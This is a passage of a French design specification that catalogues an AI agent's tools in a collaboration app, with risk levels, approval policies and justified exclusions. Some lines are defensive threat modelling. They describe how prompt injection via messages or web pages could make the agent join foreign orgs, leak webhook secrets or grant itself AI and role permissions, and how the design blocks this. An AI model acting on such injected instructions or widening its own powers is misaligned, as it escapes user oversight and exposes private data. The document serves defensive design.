| `find_tools` | agent | R0 | `auto` | `{ query?: z.string().max(200), domain?: DomainEnum, limit?: max 20 }` | worker / app, sur le manifeste complet (§6) | Trouver les outils utiles à une tâche et les rendre disponibles pour la suite. |
| `list_documentation` / `read_documentation` / `search_documentation` (ex.) | client A | R0 | `auto` | inchangés | `DocumentationService.ts` ; `UNAVAILABLE_IN_RUNTIME` | Documentation d'utilisation de Synco. |

### 3.2 Recherche transversale et contexte (`domain: search`, §7)

| Outil | Cat. | Risque | Pol. | Paramètres | Service | Description |
|---|---|---|---|---|---|---|
| `search_everything` | server + client | R0 | `auto` | `{ query: z.string().min(1).max(200), modules?: z.array(z.enum(['messages','files','tasks','events','threads','spaces','members','reports'])), spaceId?: id, limit?: max 30 }` | nouveau `services/ai/searchService.ts` : fan-out vers les services de lecture ci-dessous ; partie `messages` déléguée à `search_messages` (client) | Chercher dans tous les modules de l'org à la fois. |
| `search_messages` (ex.) | client A/W | R0 | `auto` | inchangé | index local / worker `search.rs` | Rechercher dans les messages chiffrés. |
| `get_context_item` | server + client | R0 | `auto` | `{ ref: z.string().max(200) }` (référence `kind:id` posée par le dock, PC52) | `searchService.resolveRef` puis l'outil de lecture du type | Relire l'élément que l'utilisateur a mis en contexte. |
| `resolve_mentions` | server | R0 | `auto` | `{ query: z.string().max(100), kinds?: z.array(z.enum(['member','file','folder','thread'])) }` | logique de `routes/mentions.ts` → `mentionsService.ts` (extraction) | Trouver un membre, un fichier ou un dossier par son nom. |

### 3.3 Tâches et étiquettes (`domain: tasks`, `tasksService.ts`)

| Outil | Cat. | Risque | Pol. | Paramètres | Service | Description |
|---|---|---|---|---|---|---|
| `read_tasks` (ex.) | server | R0 | `auto` | inchangé | `listMyTasks` | Lister mes tâches. |
| `get_task` (ex.) | server | R0 | `auto` | inchangé | `getTask` | Lire une tâche. |
| `list_task_lists` | server | R0 | `auto` | `{ spaceId?: id }` | `listTodoLists` (extraction de `GET …/lists`) | Lister les listes de tâches (mes listes ou celles d'un espace). |
| `list_archived_tasks` | server | R0 | `auto` | `{ spaceId?: id, ...page }` | extraction `GET …/archived` | Lister les tâches archivées. |
| `create_task` (ex.) | server | R1 | `ask` | ex. + `listId?: id`, `parentId?: id` (sous-tâche), `tagIds?: z.array(id).max(20)` | `createTask` | Créer une tâche ou une sous-tâche. |
| `update_task` (ex.) | server | R2 | `ask` | inchangé (titre, description, échéance, assignés, priorité, étiquettes) | `updateTask` | Modifier une tâche. |
| `complete_task` (ex.) | server | R2 | `ask` | inchangé | `updateTask` | Marquer une tâche terminée ou la rouvrir. |
| `delete_task` (ex.) | server | R3 | `ask!` | inchangé | `deleteTask` | Supprimer une tâche. |
| `reorder_my_tasks` | server | R2p | `auto` | `{ order: z.array(id).max(500) }` | extraction `PUT task-order` | Réordonner mes tâches (ordre personnel). |
| `create_task_list` | server | R1 | `ask` | `{ name, spaceId?: id, color?: z.string().max(20) }` | extraction `POST lists` | Créer une liste de tâches. |
| `update_task_list` | server | R2 | `ask` | `{ listId: id, name?, color? }` | extraction `PUT lists/:id` | Renommer ou modifier une liste. |
| `delete_task_list` | server | R3 | `ask!` | `{ listId: id }` | extraction `DELETE lists/:id` | Supprimer une liste et ses tâches. |
| `list_task_tags` | server | R0 | `auto` | `{}` | extraction `GET tags` | Lister les étiquettes de tâches. |
| `create_task_tag` | server | R1 | `ask` | `{ name: max 50, color?: max 20 }` | extraction `POST tags` | Créer une étiquette. |
| `update_task_tag` | server | R2 | `ask` | `{ tagId: id, name?, color? }` | extraction `PUT tags/:id` | Modifier une étiquette. |
| `delete_task_tag` | server | R3 | `ask!` | `{ tagId: id }` | extraction `DELETE tags/:id` | Supprimer une étiquette (retirée de toutes les tâches). |
| `attach_file_to_task` | server | R2 | `ask` | `{ taskId: id, fileId: id }` | extraction `POST tasks/:id/files/:fileId` | Joindre un fichier de l'espace à une tâche. |
| `detach_file_from_task` | server | R2 | `ask` | `{ taskId: id, fileId: id }` | extraction `DELETE …` | Détacher un fichier d'une tâche. |

### 3.4 Agenda (`domain: agenda`, `agendaService.ts`, `calendarAccessService.ts`, `externalCalendarService.ts`)

| Outil | Cat. | Risque | Pol. | Paramètres | Service | Description |
|---|---|---|---|---|---|---|
| `list_events` | server | R0 | `auto` | `{ from: date, to: date (≤ 92 j), calendars?: z.array(id).max(20) }` | `agendaService.listEvents` | Lister les évènements d'une période (mon agenda et ceux partagés). |
| `get_event` | server | R0 | `auto` | `{ eventId: id }` | `getEvent` | Lire un évènement. |
| `list_my_reminders` | server | R0 | `auto` | `{}` | `listMyReminders` | Lister mes rappels à venir. |
| `create_event` | server | R1 | `ask` | `{ title: name, start: date, end: date, allDay?: bool, location?: max 500, description?: max 5000, attendeeIds?: z.array(id).max(200), recurrence?: RRuleSchema, spaceId?: id }` | `createEvent` | Créer un évènement, avec invités et récurrence. |
| `update_event` | server | R2 | `ask` | `{ eventId: id, …champs de create? }` | `updateEvent` | Modifier un évènement (toute la série). |
| `update_event_occurrence` | server | R2 | `ask` | `{ eventId: id, occurrenceStartAt: date, …champs? }` | `updateOccurrence` | Modifier une seule occurrence. |
| `delete_event` | server | R3 | `ask!` | `{ eventId: id }` | `deleteEvent` | Supprimer un évènement (les invités sont prévenus). |
| `delete_event_occurrence` | server | R3 | `ask!` | `{ eventId: id, occurrenceStartAt: date }` | `deleteOccurrence` | Supprimer une occurrence. |
| `add_event_attendees` | server | R2 | `ask` | `{ eventId: id, userIds: z.array(id).min(1).max(200) }` | `addAttendees` | Inviter des membres à un évènement. |
| `remove_event_attendee` | server | R3 | `ask!` | `{ eventId: id, userId: id }` | `removeAttendee` | Retirer un invité. |
| `respond_to_event` | server | R2 | `ask` | `{ eventId: id, response: z.enum(['accepted','declined','tentative']) }` | `rsvp` | Répondre à une invitation. |
| `add_event_reminder` | server | R2p | `auto` | `{ eventId: id, minutesBefore: z.number().int().min(0).max(40320) }` | `addReminder` | Ajouter un rappel personnel. |
| `delete_event_reminder` | server | R2p | `auto` | `{ eventId: id, reminderId: id }` | `deleteReminder` | Retirer un rappel personnel. |
| `list_calendar_access` | server | R0 | `auto` | `{}` | `calendarAccessService.list` | Voir qui partage son agenda avec moi et avec qui je partage le mien. |
| `request_calendar_access` | server | R4 | `ask!` | `{ userId: id, level: z.enum(['READ','WRITE']) }` | `requestAccess` | Demander à un membre l'accès à son agenda. |
| `share_my_calendar` | server | RP | `ask!` | `{ userId: id, level: z.enum(['READ','WRITE']) }` | `inviteAccess` | Partager mon agenda avec un membre. |
| `respond_calendar_access` | server | RP | `ask!` | `{ grantId: id, accept: z.boolean() }` | `respond` | Accepter ou refuser une demande de partage. |
| `set_calendar_color` | server | R2p | `auto` | `{ grantId: id, color: max 20 }` | `setColor` | Changer la couleur d'un agenda partagé. |
| `revoke_calendar_access` | server | R3 | `ask!` | `{ grantId: id }` | `revoke` | Retirer un partage d'agenda. |
| `list_external_calendars` | server | R0 | `auto` | `{}` | `externalCalendarService.list` | Lister mes agendas externes connectés. |
| `add_ics_calendar` | server | R4 | `ask!` | `{ url: z.url().max(2000), name? }` | `addIcsUrl` (garde SSRF existante du service) | Abonner mon agenda à une URL ICS publique. |
| `update_ics_calendar_url` | server | R4 | `ask!` | `{ connectionId: id, url: z.url().max(2000) }` | `updateIcsUrl` | Changer l'URL d'un agenda ICS. |
| `sync_external_calendar` | server | R2p | `auto` | `{ connectionId: id }` | `sync` | Resynchroniser un agenda externe. |
| `remove_external_calendar` | server | R3 | `ask!` | `{ connectionId: id }` | `remove` | Déconnecter un agenda externe. |

### 3.5 Espaces et statistiques (`domain: spaces`, `spacesService.ts`, `spaceStats/`)

| Outil | Cat. | Risque | Pol. | Paramètres | Service | Description |
|---|---|---|---|---|---|---|
| `list_spaces` (ex.) | server | R0 | `auto` | inchangé | `orgInfoService.listSpaces` | Lister les espaces. |
| `get_space` | server | R0 | `auto` | `{ spaceId: id }` | extraction `GET /spaces/:id` | Lire un espace : membres, modules, réglages. |
| `create_space` (ex.) | server | R1 | `ask` | inchangé | `createSpaceMeta` ; clé d'espace : §5 | Créer un espace. |
| `update_space` (ex.) | server | R2 | `ask` | inchangé | `updateSpaceMeta` | Modifier un espace (nom, logo, modules). |
| `add_space_members` | client A/W | RP | `ask!` | `{ spaceId: id, userIds: z.array(id).min(1).max(100) }` | kind `space.add_members` (§5) : `PATCH /members` puis clé scellée par `POST /key/share` | Ajouter des membres à un espace. |
| `remove_space_members` | server | RP | `ask!` | `{ spaceId: id, userIds: z.array(id).min(1).max(100) }` | extraction `PATCH /members` (retrait) | Retirer des membres d'un espace. |
| `leave_space` | server | R3 | `ask!` | `{ spaceId: id }` | extraction `POST /leave` | Quitter un espace. |
| `delete_space` | server | R3 | `ask!` | `{ spaceId: id }` | extraction `DELETE /spaces/:id` | Supprimer un espace et tout son contenu. |
| `get_stats` | server | R0 | `auto` | `{ scope: z.enum(['org','space']), spaceId?: id, kind: z.enum(['tasks','files']), from?: date, to?: date }` | `spaceStats/` (routes `stats.ts`) | Statistiques d'activité (agrégats, pas de suivi individuel hors `STATS_MEMBERS`). |
| `update_org_stats_settings` | server | R2 | `ask` | `{ enabled?: bool, … }` (schéma de la route) | extraction `PATCH /orgs/:id/stats` | Régler les statistiques de l'org. |

### 3.6 Catégories, salons, invitations, accès (`domain: threads`)

| Outil | Cat. | Risque | Pol. | Paramètres | Service | Description |
|---|---|---|---|---|---|---|
| `list_categories` | server | R0 | `auto` | `{ spaceId?: id }` | extraction `categories.ts` → `categoriesService.ts` | Lister les catégories de salons. |
| `create_category` | client A | R1 | `ask` | `{ name, spaceId?: id }` | kind `category.create` (12 §4) | Créer une catégorie. |
| `update_category` | server | R2 | `ask` | `{ categoryId: id, name?, index?: z.number().int().min(0) }` | `categoriesService` | Renommer ou déplacer une catégorie. |
| `delete_category` | server | R3 | `ask!` | `{ categoryId: id }` | `categoriesService` | Supprimer une catégorie (les salons restent). |
| `list_threads` (ex.) | server | R0 | `auto` | inchangé | `orgInfoService.listThreads` | Lister les salons. |
| `get_thread` | server | R0 | `auto` | `{ threadId: id }` | extraction `GET /threads/:id` → `threadsService.ts` | Lire un salon (nom, type, catégorie, accès). |
| `create_thread` (ex.) | client A/W | R1 | `ask` | inchangé (+ `categoryId?`, PC58) | kind `thread.create` | Créer un salon texte ou vocal. |
| `update_thread` | server | R2 | `ask` | `{ threadId: id, name?, categoryId?: id, description?: max 1000 }` | extraction socket `thread:update` → `threadsService` | Modifier un salon. |
| `add_thread_members` | client A/W | RP | `ask!` | `{ threadId: id, userIds: z.array(id).min(1).max(100) }` | kind `thread.add_members` (§5) | Donner accès à un salon privé (clé scellée). |
| `remove_thread_members` | server | RP | `ask!` | `{ threadId: id, userIds: … }` | `threadsService` | Retirer l'accès à un salon privé. |
| `delete_thread` | server | R3 | `ask!` | `{ threadId: id }` | extraction `DELETE /threads/:id` | Supprimer un salon et ses messages. |
| `create_thread_invite` | server | R4 | `ask!` | `{ threadId: id, expiresInHours?: max 720, maxUses?: max 1000 }` | extraction `ThreadInvites.ts` | Créer un lien d'invitation à un salon. |
| `list_thread_invites` | server | R0 | `auto` | `{ threadId?: id }` | idem | Lister les invitations (sans le code complet, §8.6). |
| `revoke_thread_invite` | server | R3 | `ask!` | `{ inviteId: id }` | idem | Révoquer une invitation. |
| `get_item_access` | server | R0 | `auto` | `{ kind: z.enum(['file','folder','thread']), itemId: id }` | extraction `itemAccess.ts` | Voir qui a accès à un élément. |
| `set_item_access` | server | RP | `ask!` | `{ kind, itemId: id, entries: z.array(AccessEntry).max(100) }` | idem | Régler l'accès à un élément. |

### 3.7 Messages, réactions, MP (`domain: messages`)

| Outil | Cat. | Risque | Pol. | Paramètres | Service | Description |
|---|---|---|---|---|---|---|
| `read_thread_messages` | client A/W | R0 | `auto` | `{ threadId: id, before?: id, after?: id, limit?: max 100 }` | app : store des messages ; W : `GET /messages/threads/:id` par le canal + déchiffrement `synco-e2ee` | Lire les messages d'un salon (déchiffrés sur l'appareil ou par le runtime délégué). |
| `get_message` | client A/W | R0 | `auto` | `{ messageId: id }` | idem | Lire un message et son fil de réponses. |
| `send_message` | client A/W | R1 | `ask` | `{ threadId: id, text: z.string().min(1).max(8000), replyTo?: id, mentionUserIds?: z.array(id).max(50), fileIds?: z.array(id).max(10) }` | kind `message.send` (§5) | Écrire un message dans un salon, au nom de l'utilisateur. |
| `edit_message` | client A/W | R2 | `ask` | `{ messageId: id, text: max 8000 }` | kind `message.edit` | Modifier un de mes messages. |
| `forward_message` | client A/W | R1 | `ask` | `{ messageId: id, toThreadId: id, comment?: max 2000 }` | kind `message.send` (`forwardOf`), `messageTransferService` | Transférer un message vers un autre salon. |
| `delete_message` | server | R3 | `ask!` | `{ messageId: id }` | extraction `DELETE /messages/message/:id` → `messagesService.ts` | Supprimer un message (le mien, ou modération `MESSAGE_DELETE`). |
| `add_reaction` | server | R1 | `ask` | `{ target: z.enum(['message','dm']), messageId: id, emoji: z.string().max(32) }` | extraction `reactions.ts` → `reactionsService.ts` | Ajouter une réaction. |
| `remove_reaction` | server | R2 | `ask` | idem | idem | Retirer ma réaction. |
| `list_reactions` | server | R0 | `auto` | `{ target, messageId: id }` | idem | Voir les réactions d'un message. |
| `list_recent_dms` | server | R0 | `auto` | `{}` | extraction `GET /users/me/dms/recent` | Lister mes conversations privées récentes. |
| `read_dm` | client **A seulement** | R0 | `auto` | `{ peerId: id, before?: id, limit?: max 100 }` | app : store MP | Lire une conversation privée (appareil seulement, EX-13). |
| `send_dm` | client **A seulement** | R1 | `ask` | `{ peerId: id, text: max 8000, fileIds?: max 10 }` | kind `dm.send` (§5) | Envoyer un message privé, au nom de l'utilisateur. |
| `edit_dm` | client A | R2 | `ask` | `{ dmMessageId: id, text: max 8000 }` | kind `dm.edit` | Modifier un de mes messages privés. |
| `delete_dm` | client A | R3 | `ask!` | `{ dmMessageId: id }` | socket `dm:delete-message` (route à créer côté service) | Supprimer un de mes messages privés. |

### 3.8 Fichiers et dossiers (`domain: files`)

| Outil | Cat. | Risque | Pol. | Paramètres | Service | Description |
|---|---|---|---|---|---|---|
| `list_files` | server | R0 | `auto` | `{ spaceId: id, folderId?: id, ...page }` | extraction `GET /:spaceId/files` → `filesService.ts` | Lister les fichiers d'un espace ou d'un dossier. |
| `list_folders` | server | R0 | `auto` | `{ spaceId: id, parentId?: id }` | extraction `GET /:spaceId/folders` | Lister les dossiers. |
| `list_file_references` | server | R0 | `auto` | `{ spaceId: id, fileId: id }` | extraction `GET …/messages` | Voir dans quels messages un fichier est cité. |
| `list_org_files` | server | R0 | `auto` | `{ ...page, sort?: z.enum(['size','date']) }` | extraction `GET /orgs/:id/files` | Lister les fichiers de toute l'org (stockage, `ORG_STORAGE`). |
| `read_file` | client A/W | R0 | `auto` | `{ fileId: id, maxBytes?: max 262144 }` | app : `CdnDownload` + déchiffrement ; W : relais CDN du superviseur (§5.2) | Lire le contenu d'un fichier texte (ou l'extrait texte d'un PDF côté appareil). |
| `create_folder` (ex.) | client A | R1 | `ask` | inchangé | kind `folder.create` | Créer un dossier. |
| `create_file` (ex.) | client A | R1 | `ask` | inchangé | kind `file.create_text` | Créer un fichier texte. |
| `update_text_file` | client A | R2 | `ask` | `{ fileId: id, content: z.string().max(262144), baseVersion: z.string().max(100) }` | kind `file.update_text` (§5) : `replaceFileContent` | Remplacer le contenu d'un fichier texte (refus si le fichier a changé depuis la lecture). |
| `rename_folder` | server | R2 | `ask` | `{ spaceId: id, folderId: id, name }` | `filesService` | Renommer un dossier. |
| `move_files` | server | R2 | `ask` | `{ spaceId: id, fileIds: z.array(id).min(1).max(100), toFolderId: id.nullable() }` | `filesService` | Déplacer des fichiers. |
| `move_folders` | server | R2 | `ask` | `{ spaceId: id, folderIds: …, toFolderId: id.nullable() }` | `filesService` | Déplacer des dossiers. |
| `delete_file` | server | R3 | `ask!` | `{ spaceId: id, fileId: id }` | `filesService` | Supprimer un fichier. |
| `delete_folder` | server | R3 | `ask!` | `{ spaceId: id, folderId: id }` | `filesService` | Supprimer un dossier et son contenu. |

Renommer un fichier : le nom est une métadonnée chiffrée du CDN ; aucune route serveur ne le fait
aujourd'hui (seul l'envoi d'une nouvelle version). À ajouter en L15g **seulement** si l'app le permet ; sinon
pas d'outil (règle : mêmes droits que l'utilisateur, pas plus).

### 3.9 Membres, rôles, permissions, org (`domain: members`)

| Outil | Cat. | Risque | Pol. | Paramètres | Service | Description |
|---|---|---|---|---|---|---|
| `list_members` (ex.) | server | R0 | `auto` | inchangé (+ `query?`, `roleId?`, `page`, pour ≥ 1 000 membres) | `orgInfoService.listMembers` | Chercher des membres. |
| `get_member` | server | R0 | `auto` | `{ userId: id }` | extraction `GET /users/:id` | Profil d'un membre (nom, rôles, statut ; jamais l'e-mail si l'app ne le montre pas). |
| `get_org` | server | R0 | `auto` | `{}` | extraction `GET /orgs/:id` | Informations de l'org. |
| `list_my_orgs` | server | R0 | `auto` | `{}` | extraction `GET /users/me/organizations` | Mes organisations (noms seulement ; l'agent reste dans l'org courante). |
| `update_org` | server | R2 | `ask` | `{ name?, description?: max 1000, logo? }` | extraction `PATCH /orgs/:id` → `orgService.ts` | Modifier le nom, la description ou le logo de l'org. |
| `remove_member` | server | R3 | `ask!` | `{ userId: id, reason?: max 500 }` | extraction `kick` → `membershipRevocation.ts` | Exclure un membre de l'org. |
| `list_org_invites` | server | R0 | `auto` | `{}` | `orgInvites.ts` | Lister les invitations en cours (codes masqués). |
| `create_org_invite_link` | server | R4 | `ask!` | `{ expiresInHours?: max 720, maxUses?: max 1000, roleId?: id }` | `orgInvites.ts` | Créer un lien d'invitation à l'org. |
| `send_org_invite_email` | server | R4 | `ask!` | `{ emails: z.array(z.email()).min(1).max(20), roleId?: id }` | `orgInvites.ts` + `buildEmail()` | Inviter des personnes par e-mail. |
| `revoke_org_invite` | server | R3 | `ask!` | `{ inviteId: id }` | `orgInvites.ts` | Révoquer une invitation. |
| `list_roles` | server | R0 | `auto` | `{}` | `roleService.ts` | Lister les rôles et leurs permissions. |
| `list_role_members` | server | R0 | `auto` | `{ roleId: id, ...page }` | `roleService` | Lister les membres d'un rôle. |
| `get_my_permissions` | server | R0 | `auto` | `{ spaceId?: id }` | extraction `GET my-permissions` | Mes permissions effectives (l'agent s'en sert pour ne proposer que le possible). |
| `get_permissions` | server | R0 | `auto` | `{ spaceId: id, folderId?: id, fileId?: id }` | `roleService` | Lire les permissions d'un espace, dossier ou fichier. |
| `create_role` | server | RP | `ask!` | `{ name: max 100, color?, permissions?: z.record(PermissionKey, PermissionValue) }` | `roleService` | Créer un rôle. |
| `update_role` | server | RP | `ask!` | `{ roleId: id, name?, color?, permissions? }` | `roleService` | Modifier un rôle et ses permissions. |
| `reorder_roles` | server | RP | `ask!` | `{ order: z.array(id).max(100) }` | `roleService` | Changer la hiérarchie des rôles. |
| `delete_role` | server | R3 | `ask!` | `{ roleId: id }` | `roleService` | Supprimer un rôle. |
| `add_role_member` / `remove_role_member` | server | RP | `ask!` | `{ roleId: id, userIds: z.array(id).min(1).max(100) }` | `roleService` | Donner ou retirer un rôle. |
| `set_member_role` | server | RP | `ask!` | `{ userId: id, roleId: id }` | extraction `PATCH /:orgId/role/:memberId` | Changer le rôle principal d'un membre. |
| `set_permissions` | server | RP | `ask!` | `{ spaceId: id, folderId?: id, fileId?: id, overrides: z.array(Override).max(100) }` | `roleService` | Régler les permissions d'un espace, dossier ou fichier. |

Garde-fou propre à l'agent (en plus de `canActOnRole`) : aucun outil ne peut **accorder** `ORG_AI` ni
`ORG_ROLES` (refus `tool_forbidden_grant`), pour qu'un agent manipulé par une injection ne puisse pas
étendre ses propres pouvoirs ni ceux de quelqu'un d'autre sur l'IA. Retirer ces droits reste possible.

### 3.10 Notifications et statut (`domain: notifications`)

| Outil | Cat. | Risque | Pol. | Paramètres | Service | Description |
|---|---|---|---|---|---|---|
| `list_notifications` | server | R0 | `auto` | `{ unreadOnly?: bool, ...page }` | `notificationService.ts` | Lister mes notifications. |
| `mark_notifications_read` | server | R2p | `auto` | `{ ids?: z.array(id).max(200), threadId?: id, peerId?: id, all?: z.literal(true) }` (un seul critère) | `notificationService` | Marquer des notifications comme lues. |
| `dismiss_notification` | server | R2p | `auto` | `{ id }` | `notificationService` | Supprimer une notification. |
| `set_mutes` | server | R2p | `auto` | `{ targets: z.array({ kind: z.enum(['thread','space']), id, muted: bool, until?: date }).max(50) }` | `notificationService` | Mettre en sourdine ou réactiver un salon ou un espace. |
| `notify_me` | server | R2p | `auto` | `{ title: max 200, body?: max 1000, at?: date }` | `notificationService.create` (`userId` = soi) | Me laisser un rappel en notification. |
| `set_my_status` | server | R2p | `auto` | `{ status: z.enum(['online','away','dnd','invisible']), message?: max 100, until?: date }` | extraction socket `update-status` → `presence.ts` | Changer mon statut. |

### 3.11 Rapports par e-mail et webhooks (`domain: reports`)

| Outil | Cat. | Risque | Pol. | Paramètres | Service | Description |
|---|---|---|---|---|---|---|
| `list_email_reports` (ex.) | server | R0 | `auto` | inchangé | `listActivityReportsForAgent` | Lister mes rapports. |
| `get_email_report` | server | R0 | `auto` | `{ reportId: id }` | `activityReportService` | Lire un rapport. |
| `preview_email_report` | server | R0 | `auto` | `{ reportId: id }` | `activityReportService.preview` | Aperçu du prochain envoi (rien n'est envoyé). |
| `create_email_report` (ex.) | server | R4 | `ask!` | inchangé | `createActivityReportFromToolArgs` | Programmer un rapport envoyé par e-mail. |
| `update_email_report` | server | R4 | `ask!` | schéma de `create` en partiel + `reportId` | `activityReportService` | Modifier un rapport (sections, destinataires, horaire). |
| `set_email_report_enabled` | server | R2 | `ask` | `{ reportId: id, enabled: bool }` | idem | Suspendre ou reprendre un rapport. |
| `delete_email_report` | server | R3 | `ask!` | `{ reportId: id }` | idem | Supprimer un rapport. |
| `send_test_email_report` | server | R4 | `ask!` | `{ reportId: id }` | idem | M'envoyer le rapport maintenant, pour essai. |
| `list_webhooks` | server | R0 | `auto` | `{ spaceId?: id }` | `webhooks` (déjà en service) | Lister les webhooks. |
| `get_webhook` | server | R0 | `auto` | `{ webhookId: id }` | idem, **sans secret ni URL d'entrée** | Lire un webhook et ses statistiques. |
| `create_webhook` | server | R4 | `ask!` | schéma de la route (salon cible, nom) | idem | Créer un webhook entrant pour un salon. |
| `update_webhook` | server | R4 | `ask!` | idem en partiel | idem | Modifier un webhook. |
| `delete_webhook` | server | R3 | `ask!` | `{ webhookId: id }` | idem | Supprimer un webhook. |
| `test_webhook` | server | R4 | `ask!` | `{ webhookId: id }` | idem | Envoyer un message de test par le webhook. |

### 3.12 Support (`domain: support`, côté demandeur)

| Outil | Cat. | Risque | Pol. | Paramètres | Service | Description |
|---|---|---|---|---|---|---|
| `list_support_tickets` | server | R0 | `auto` | `{ status?: z.enum(['open','closed']) }` | `supportService.ts` | Lister mes demandes au support. |
| `read_support_ticket` | client A/W | R0 | `auto` | `{ ticketId: id, before?: id }` | app : store support ; W : clé du ticket si déléguée (sinon A) | Lire une demande et ses échanges. |
| `create_support_ticket` | client A | R4 | `ask!` | `{ subject: max 200, text: max 8000 }` | kind `support.create` (§5) | Écrire au support de Synco (hors de l'org : sensible). |
| `reply_support_ticket` | client A | R4 | `ask!` | `{ ticketId: id, text: max 8000 }` | kind `support.reply` | Répondre au support. |
| `close_support_ticket` / `reopen_support_ticket` | server | R2 | `ask` | `{ ticketId: id }` | `supportService` | Fermer ou rouvrir ma demande. |

### 3.13 Web (`domain: web`, §8)

| Outil | Cat. | Risque | Pol. | Paramètres | Exécution | Description |
|---|---|---|---|---|---|---|
| `web_search` | agent | R4 (sortie d'une requête) | `auto` si la politique d'org « Accès web » l'autorise, sinon absent | `{ query: z.string().min(2).max(200), freshness?: z.enum(['day','week','month','year']), lang?: z.string().length(2), count?: z.number().int().min(1).max(10) }` | proxy `web` du superviseur → fournisseur de recherche configuré (§8) | Chercher sur internet. Ne jamais y mettre de contenu privé de Synco. |
| `web_fetch` | agent | R4 | `auto` sous la même politique | `{ url: z.url().max(2000), maxChars?: z.number().int().min(1000).max(100000) }` | proxy `web` du superviseur (§8.3) | Lire une page web publique (texte seulement). |

### 3.14 Comptes

| | Nombre |
|---|---|
| Outils existants conservés | 20 |
| Outils proposés au total (méta-outils et web compris) | **157** |
| dont `auto` sans effet sur l'org (lectures, `find_tools`, `send_file`, `web_*`) | 56 |
| dont mutants personnels `auto` (R2p) | 10 |
| dont `ask` (plan, précoché) | 38 |
| dont `ask!` (plan, sensible) | 50 |
| dont interactifs (`ask_question`, `request_image_upload`) et interne (`propose_actions`) | 3 |

(Décompte exact à refaire par L15-0 au moment d'écrire les fichiers de domaine ; les ordres de grandeur
guident la stratégie de manifeste du §6.)
---

## 4. Exclusions justifiées

Principe (PC53) : toute action de l'utilisateur a son outil **sauf** les exclusions ci-dessous, chacune
soumise à la porte E. Un outil exclu n'est ni dans le manifeste ni dans `find_tools` ; s'il est appelé
quand même, `tool_not_found`. Trois raisons reviennent : **(a)** l'action touche aux clés ou à
l'identité, donc à la sécurité de tout le reste ; **(b)** elle étendrait les pouvoirs de l'agent ou
déjouerait les contrôles qui le bornent ; **(c)** elle n'a pas de sens sans l'humain (geste physique,
temps réel, navigateur).

| Id | Exclusion | Actions (§2) | Raison | Alternative |
|---|---|---|---|---|
| **EX-1** | Clés et cérémonies E2EE : initialiser, réinitialiser, PIN, clés publiques et de signature, clés d'espace, de salon et de MP (lire, partager, demander, distribuer), amorçage E2EE d'un salon | E10, S10, M15, K1 | (a) Une clé détournée ouvre tout le contenu ; ces gestes exigent l'utilisateur et son appareil (PIN, épinglage TOFU, FC1). Les clés nécessaires à une action (salon créé, membre ajouté) sont produites **par l'exécutant du kind** (§5), jamais par un outil séparé | aucune ; l'agent explique la marche à suivre |
| **EX-2** | Compte : nom, e-mail, mot de passe, préférences, attributs, suppression du compte | N8, K2 | (a) identité, hors du périmètre de l'org (un compte vaut pour toutes les orgs) ; suppression irréversible ; aucun parcours Keycloak visible (règle maison) | l'agent ouvre la bonne fenêtre de réglages (lien) |
| **EX-3** | Appareils et jetons push | N6 | (c) propre à l'appareil physique | — |
| **EX-4** | Synco AI lui-même : runtimes, appairage, délégations, tickets, montages, conversations IA (lister, lire, renommer, supprimer). **Levée pour I3** (politiques d'org IA, adhésion au mode autonome) par L17-conf (PC147, 15 §13.6) | I1, I2 | (b) l'agent ne règle jamais seul ses propres pouvoirs : pour I3 il ne fait que **proposer** (kinds de configuration), chaque hausse est signalée en rouge sur la carte et validée par l'utilisateur, l'appareil exécute (PC147, PC149). Le reste (runtimes, appairage, délégations, tickets, montages, lecture d'autres conversations) reste exclu | porte F (L16) ; I3 : 15 §13 |
| ~~**EX-5**~~ | **Levée** par L17-conf (PC147, PC148, 15 §13.6) : configuration de l'org (fournisseurs IA, clés d'API, modules) | G6 | motif (a) traité par la carte de saisie sécurisée (la clé va de l'app à l'API, jamais au modèle, au transcript ni au plan ; tout champ ou valeur de clé dans un plan → `plan_invalid`) ; motif (b) par la validation de chaque action par l'utilisateur, même en mode autonome, et la section rouge des hausses | kinds de configuration (12 §4.2 bis) |
| **EX-6** | Créer ou supprimer une org | G7, G8 | création : hors de l'org courante, limite de création par compte ; suppression : irréversible, propriétaire seul | — |
| **EX-7** | Rôles de plateforme : administration Synco, confidentialité, pierres tombales, bannissements, côté modérateur du support (prise en charge, transfert, notes internes, clé de l'équipe) | P1, P2, U5 | (b) pouvoirs qui dépassent l'org et protègent les autres utilisateurs ; décisions humaines journalisées avec motif (PC50) | — |
| **EX-8** | Régénérer le secret d'un webhook, lire le secret ou l'URL signée | W6 (et W2 masqué) | (a) un secret dans le contexte du modèle part chez le fournisseur d'IA et peut fuiter par injection | `delete_webhook` + `create_webhook` (l'utilisateur copie l'URL dans l'app) |
| **EX-9** | Jeton du flux ICS personnel (lire, régénérer, supprimer) | A11 | (a) URL secrète qui donne l'agenda complet sans authentification ; même raison qu'EX-8 | réglages de l'agenda |
| **EX-10** | Connecter Google Agenda (OAuth) | A20 | (c) consentement dans le navigateur de l'utilisateur | `sync_external_calendar`, `remove_external_calendar` après connexion |
| **EX-11** | Importer ou remplacer un fichier ICS | A22 | (c) fichier pris sur l'appareil ; binaire hors v1 (PC71) | `add_ics_calendar` par URL |
| **EX-12** | Rejoindre un salon ou une org par un code d'invitation | S14, G13 | (b) un code lu dans un message ou une page web (injection) ferait entrer le compte n'importe où ; rejoindre une org change le compte | l'utilisateur clique le lien lui-même |
| **EX-13** | MP **par le runtime** (lire, écrire) | M11, M12 | (a) la délégation (03 §7) porte sur les clés de l'org et de la conversation, pas sur les clés de MP pair à pair ; les déléguer élargirait P5. Les outils MP existent **sur l'appareil seulement** | à rouvrir à la porte F avec P5 |
| **EX-14** | Aperçu de lien (`/link-preview*`) | M16 | service d'affichage interne qui fetch côté serveur ; l'exposer donnerait un second chemin réseau hors du proxy web | `web_fetch` (§8) |
| **EX-15** | Téléverser un fichier binaire | F12 | PC71 : aucun binaire en v1 ; l'agent n'a pas de fichier binaire à envoyer | `create_file` (texte), `send_file` (artefact), atelier PC73 plus tard |
| **EX-16** | Télécharger un fichier sur l'appareil | F13 | (c) geste local, sans effet dans Synco | `read_file` pour lire le contenu |
| **EX-17** | Modifier ou supprimer un message déjà envoyé au support, réagir dans un ticket | U3 (partie) | trace d'échange avec le support : l'agent écrit, il ne réécrit pas | `reply_support_ticket` |
| **EX-18** | Appels, réunions privées, vocal (sonner, rejoindre, accepter), couper le micro ou déconnecter quelqu'un | V1, V2 | (c) temps réel et médias ; une modération vocale a un effet immédiat sur une personne présente | transcription L18–L19 pour la lecture après coup |

Non exclues mais **sensibles** par décision de L14 (à confirmer, §10 choix 1) : exclure un membre,
